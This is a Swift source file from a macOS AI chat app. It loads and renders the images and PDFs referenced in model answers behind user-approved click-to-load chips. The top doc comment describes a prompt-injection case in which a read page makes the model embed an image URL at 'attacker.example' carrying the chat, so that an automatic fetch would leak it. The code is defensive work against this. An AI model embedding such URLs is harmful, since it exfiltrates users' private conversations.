import SwiftUI
import AppKit
import Combine
import PDFKit
import ImageIO

// MARK: - Answer media (images & PDFs)

/// Downloads and caches the media an answer references. One shared instance so
/// the several mounted copies of a turn (visible thread, height probe, blur
/// overlays) resolve a URL to ONE download: finished outcomes are cached,
/// in-flight fetches are joined. http/https only — answer text comes from an
/// LLM, so every other scheme (file://, custom) stays inert, matching the link
/// policy in `InlineMarkdownText`.
///
/// Nothing is fetched until the user asks for it (ASK-11). A page the model
/// read can tell it to embed `![](https://attacker.example/p?d=<the chat>)`, and
/// an automatic fetch would send that URL — and whatever the model packed into
/// it — the moment the answer rendered. So every image and PDF preview first
/// shows as a "Show image · host" chip, and only a URL the user clicked through
/// (`approve`) is ever requested. Approval is per URL and lasts for the run of
/// the app, so the several mounted copies of one answer agree. Hosts "already
/// cited" were not used as an allow-list: the page carrying the injection is
/// usually one of the cited sources itself.
///
/// An approved fetch still goes through the app's proxy session, refuses this
/// Mac and the local network (the same test `read_page` applies), and repeats
/// that test on every redirect.
@MainActor
final class AnswerMediaLoader: ObservableObject {
    static let shared = AnswerMediaLoader()

    /// URLs the user chose to load. Published so every mounted copy of a turn
    /// swaps its chip for the picture together.
    @Published private(set) var approved: Set<String> = []

    func isApproved(_ urlString: String) -> Bool { approved.contains(urlString) }

    /// The user's click on a media chip (or a gallery's chip, for its whole run).
    func approve(_ urlStrings: [String]) {
        let fresh = Set(urlStrings).subtracting(approved)
        guard !fresh.isEmpty else { return }
        approved.formUnion(fresh)
    }

    /// The host a chip names, so the user sees where a click will send a request.
    nonisolated static func displayHost(_ urlString: String) -> String {
        guard var host = URL(string: urlString)?.host, !host.isEmpty else { return urlString }
        if host.hasPrefix("www.") { host.removeFirst(4) }
        return host
    }

    /// A rendered PDF preview: page 1 plus how much more there is.
    struct PDFPreview {
        let firstPage: NSImage
        let pageCount: Int
    }

    enum Outcome {
        case image(NSImage)
        case pdf(PDFPreview)
        case failed
    }

    private enum Kind { case image, pdf }

    private var cache: [String: Outcome] = [:]
    private var order: [String] = []   // insertion order, for eviction
    private var inflight: [String: Task<Outcome, Never>] = [:]

    /// More than this is a mistake to pull down for a chat answer.
    private nonisolated static let byteCap = 30 * 1024 * 1024
    /// Decode bound — the panel shows ~700 device pixels, so a 12-megapixel
    /// photograph should cost a thumbnail's memory, not a 50 MB bitmap.
    private nonisolated static let maxPixel: CGFloat = 1600

    func image(for urlString: String) async -> Outcome {
        await outcome(for: urlString, as: .image)
    }

    func pdf(for urlString: String) async -> Outcome {
        await outcome(for: urlString, as: .pdf)
    }

    private func outcome(for urlString: String, as kind: Kind) async -> Outcome {
        // Defence in depth: the views gate on approval before asking, and so does
        // the loader. Not cached, so a later click still loads it.
        guard isApproved(urlString) else { return .failed }
        if let hit = cache[urlString] { return hit }
        if let running = inflight[urlString] { return await running.value }
        let task = Task { await Self.fetch(urlString, as: kind) }
        inflight[urlString] = task
        let result = await task.value
        inflight[urlString] = nil
        cache[urlString] = result
        order.append(urlString)
        if order.count > 64 { cache.removeValue(forKey: order.removeFirst()) }
        return result
    }

    /// The off-main part: download, bound, decode. `nonisolated` so the fetch
    /// runs on the concurrency pool, not the main thread this class lives on.
    private nonisolated static func fetch(_ urlString: String, as kind: Kind) async -> Outcome {
        guard let url = URL(string: urlString),
              let scheme = url.scheme?.lowercased(),
              scheme == "http" || scheme == "https",
              // An answer never gets to make this Mac request its own network.
              !ReadPageTool.isLocalOrPrivateHost(url.host),
              await !ReadPageTool.resolvesToLocalAddress(url.host)
        else { return .failed }
        var request = URLRequest(url: url)
        request.timeoutInterval = 20
        // The app's session, so a manual proxy is honoured like every other
        // request the app makes; the guard refuses a redirect inward.
        guard let (data, response) = try? await ProxyConfig.urlSession.data(
                for: request, delegate: ReadPageRedirectGuard()),
              data.count <= byteCap,
              (response as? HTTPURLResponse).map({ (200..<300).contains($0.statusCode) }) ?? true
        else { return .failed }

        switch kind {
        case .image:
            guard let image = downsampled(data) else { return .failed }
            return .image(image)
        case .pdf:
            guard let doc = PDFDocument(data: data), doc.pageCount > 0,
                  let page = doc.page(at: 0)
            else { return .failed }
            let bounds = page.bounds(for: .mediaBox)
            let scale = min(2, 1200 / max(bounds.width, 1))
            let size = NSSize(width: bounds.width * scale, height: bounds.height * scale)
            return .pdf(PDFPreview(firstPage: page.thumbnail(of: size, for: .mediaBox),
                                   pageCount: doc.pageCount))
        }
    }

    /// Decode via ImageIO with a pixel cap (also normalises EXIF rotation).
    private nonisolated static func downsampled(_ data: Data) -> NSImage? {
        let options: [CFString: Any] = [
            kCGImageSourceCreateThumbnailFromImageAlways: true,
            kCGImageSourceCreateThumbnailWithTransform: true,
            kCGImageSourceThumbnailMaxPixelSize: maxPixel,
        ]
        guard let source = CGImageSourceCreateWithData(data as CFData, nil),
              let cg = CGImageSourceCreateThumbnailAtIndex(source, 0, options as CFDictionary)
        else { return nil }
        return NSImage(cgImage: cg, size: NSSize(width: cg.width, height: cg.height))
    }
}

/// Open a media reference in the default app — same scheme gate as the loader.
private func openAnswerMediaURL(_ urlString: String) {
    guard let url = URL(string: urlString),
          let scheme = url.scheme?.lowercased(),
          scheme == "http" || scheme == "https" else { return }
    NSWorkspace.shared.open(url)
}

/// The shape media takes while its download is in flight — a quiet island of
/// fixed height, so the panel settles in one reflow when the pixels land.
private struct MediaLoadingPlaceholder: View {
    var body: some View {
        RoundedRectangle(cornerRadius: 10, style: .continuous)
            .fill(Color.white.opacity(0.04))
            .frame(height: 120)
            .overlay(ProgressView().controlSize(.small).tint(.white.opacity(0.4)))
            .overlay(
                RoundedRectangle(cornerRadius: 10, style: .continuous)
                    .strokeBorder(Tokens.hairline, lineWidth: 0.5)
            )
    }
}

/// The degraded form of a media reference whose download failed (or whose
/// bytes weren't what the syntax claimed): a compact link-out chip, so the
/// reference is still reachable, never silently dropped. Not private: the
/// lightbox wears the same chip for its way out to the source.
struct MediaLinkChip: View {
    /// The leading glyph that says what KIND of thing failed to load. Nil where
    /// the chip is a plain way out to the source and the kind is already obvious
    /// (the lightbox's link, under the picture itself).
    var icon: String?
    let label: String
    var baseFont: CGFloat = 15
    var color: Color = Tokens.text1
    /// The trailing glyph: "opens elsewhere" by default. The click-to-load chip
    /// (`MediaGateChip`) has none, since its click stays in the answer.
    var trailingIcon: String? = "arrow.up.right"
    let action: () -> Void

    var body: some View {
        Button(action: action) {
            HStack(spacing: 6) {
                if let icon {
                    Image(systemName: icon)
                        .font(.sf(baseFont - 3, weight: .medium))
                }
                Text(label)
                    .font(.sf(baseFont - 1))
                    .lineLimit(1)
                    .truncationMode(.middle)
                if let trailingIcon {
                    Image(systemName: trailingIcon)
                        .font(.sf(baseFont - 5, weight: .semibold))
                        .opacity(0.6)
                }
            }
            .foregroundStyle(color.opacity(0.75))
            .padding(.horizontal, 10)
            .padding(.vertical, 6)
            .background(Capsule().fill(Color.white.opacity(0.05)))
            .overlay(Capsule().strokeBorder(Tokens.hairline, lineWidth: 0.5))
            .contentShape(Capsule())
        }
        .buttonStyle(.plain)
    }
}

/// The resting form of answer media nobody has asked for yet (ASK-11): a chip
/// that names the host the picture would come from. Clicking it approves those
/// URLs with `AnswerMediaLoader`, and every view showing them loads in place.
struct MediaGateChip: View {
    let icon: String
    let label: String
    let urlStrings: [String]
    var baseFont: CGFloat = 15
    var color: Color = Tokens.text1

    var body: some View {
        MediaLinkChip(icon: icon, label: label, baseFont: baseFont, color: color,
                      trailingIcon: nil) {
            AnswerMediaLoader.shared.approve(urlStrings)
        }
        .help(L("media.gate.help"))
    }
}

/// One `![alt](url)` reference as an inline image island. Spans the answer's
/// width (left-aligned, never upscaled past its natural size); tapping opens the
/// source in the browser.
struct AnswerImageView: View {
    let alt: String
    let urlString: String
    var baseFont: CGFloat = 15
    var color: Color = Tokens.text1

    /// Height ceiling for a tall image — enforced by capping the *width* instead
    /// of the height, so the frame keeps hugging the image (a maxHeight would
    /// pillarbox it inside a wider border).
    private static let heightCap: CGFloat = 360

    /// Nil on a surface with no lightbox over it (a preview, settings copy) —
    /// there the tap falls back to opening the source.
    @Environment(\.imageLightboxHostID) private var lightboxHostID

    @ObservedObject private var loader = AnswerMediaLoader.shared
    @State private var outcome: AnswerMediaLoader.Outcome?

    var body: some View {
        Group {
            if !loader.isApproved(urlString) {
                // Click to load (ASK-11): nothing is requested before this.
                MediaGateChip(icon: "photo",
                              label: L("media.gate.image",
                                       AnswerMediaLoader.displayHost(urlString)),
                              urlStrings: [urlString],
                              baseFont: baseFont, color: color)
            } else {
                loadedBody
            }
        }
        .frame(maxWidth: .infinity, alignment: .leading)
        .task(id: "\(urlString)|\(loader.isApproved(urlString))") {
            guard loader.isApproved(urlString) else { return }
            outcome = await AnswerMediaLoader.shared.image(for: urlString)
        }
    }

    @ViewBuilder private var loadedBody: some View {
        Group {
            switch outcome {
            case .image(let image):
                let ratio = image.size.width / max(image.size.height, 1)
                // Tapping opens the image itself (`ImageLightbox`), not the
                // browser — same gesture a card in a gallery answers to. The
                // source stays one chip away, inside the lightbox.
                Button {
                    if let hostID = lightboxHostID {
                        ImageLightboxCenter.shared.present(
                            .init(images: [AnswerImageRef(alt: alt, urlString: urlString)],
                                  index: 0, host: hostID)
                        )
                    } else {
                        openAnswerMediaURL(urlString)
                    }
                } label: {
                    Image(nsImage: image)
                        .resizable()
                        .aspectRatio(ratio, contentMode: .fit)
                        .frame(maxWidth: min(image.size.width, Self.heightCap * ratio))
                        .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                        .overlay(
                            RoundedRectangle(cornerRadius: 10, style: .continuous)
                                .strokeBorder(Tokens.hairline, lineWidth: 0.5)
                        )
                }
                .buttonStyle(.plain)
                .accessibilityLabel(alt.isEmpty ? "image" : alt)
            case .pdf, .failed:
                MediaLinkChip(icon: "photo",
                              label: alt.isEmpty ? (URL(string: urlString)?.host ?? urlString) : alt,
                              baseFont: baseFont, color: color) {
                    openAnswerMediaURL(urlString)
                }
            case nil:
                MediaLoadingPlaceholder()
            }
        }
    }
}

/// A `.pdf` reference as a document island: the first page, then a footer with
/// the document's name and page count. Tapping opens the PDF itself.
struct AnswerPDFView: View {
    let title: String
    let urlString: String
    var baseFont: CGFloat = 15
    var color: Color = Tokens.text1

    @ObservedObject private var loader = AnswerMediaLoader.shared
    @State private var outcome: AnswerMediaLoader.Outcome?

    var body: some View {
        Group {
            if !loader.isApproved(urlString) {
                // Click to load the preview (ASK-11), same as an image.
                MediaGateChip(icon: "doc.text",
                              label: L("media.gate.pdf", displayTitle,
                                       AnswerMediaLoader.displayHost(urlString)),
                              urlStrings: [urlString],
                              baseFont: baseFont, color: color)
            } else {
                loadedBody
            }
        }
        .frame(maxWidth: .infinity, alignment: .leading)
        .task(id: "\(urlString)|\(loader.isApproved(urlString))") {
            guard loader.isApproved(urlString) else { return }
            outcome = await AnswerMediaLoader.shared.pdf(for: urlString)
        }
    }

    @ViewBuilder private var loadedBody: some View {
        Group {
            switch outcome {
            case .pdf(let preview):
                Button { openAnswerMediaURL(urlString) } label: {
                    VStack(spacing: 0) {
                        Image(nsImage: preview.firstPage)
                            .resizable()
                            .scaledToFit()
                            .frame(maxHeight: 240)
                            .frame(maxWidth: .infinity)
                        Divider().overlay(Tokens.hairline)
                        HStack(spacing: 6) {
                            Image(systemName: "doc.text")
                                .font(.sf(baseFont - 3, weight: .medium))
                            Text(displayTitle)
                                .font(.sf(baseFont - 1, weight: .medium))
                                .lineLimit(1)
                                .truncationMode(.middle)
                            Spacer(minLength: 8)
                            Text(preview.pageCount == 1 ? "1 page" : "\(preview.pageCount) pages")
                                .font(.sf(baseFont - 2))
                                .opacity(0.55)
                            Image(systemName: "arrow.up.right")
                                .font(.sf(baseFont - 5, weight: .semibold))
                                .opacity(0.6)
                        }
                        .foregroundStyle(color.opacity(0.85))
                        .padding(.horizontal, 10)
                        .padding(.vertical, 7)
                    }
                    .background(
                        RoundedRectangle(cornerRadius: 10, style: .continuous)
                            .fill(Color.white.opacity(0.04))
                    )
                    .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                    .overlay(
                        RoundedRectangle(cornerRadius: 10, style: .continuous)
                            .strokeBorder(Tokens.hairline, lineWidth: 0.5)
                    )
                }
                .buttonStyle(.plain)
                .accessibilityLabel(displayTitle)
            case .image, .failed:
                MediaLinkChip(icon: "doc.text", label: displayTitle,
                              baseFont: baseFont, color: color) {
                    openAnswerMediaURL(urlString)
                }
            case nil:
                MediaLoadingPlaceholder()
            }
        }
    }

    private var displayTitle: String {
        if !title.isEmpty { return title }
        let name = URL(string: urlString)?.lastPathComponent ?? ""
        return name.isEmpty ? urlString : name
    }
}
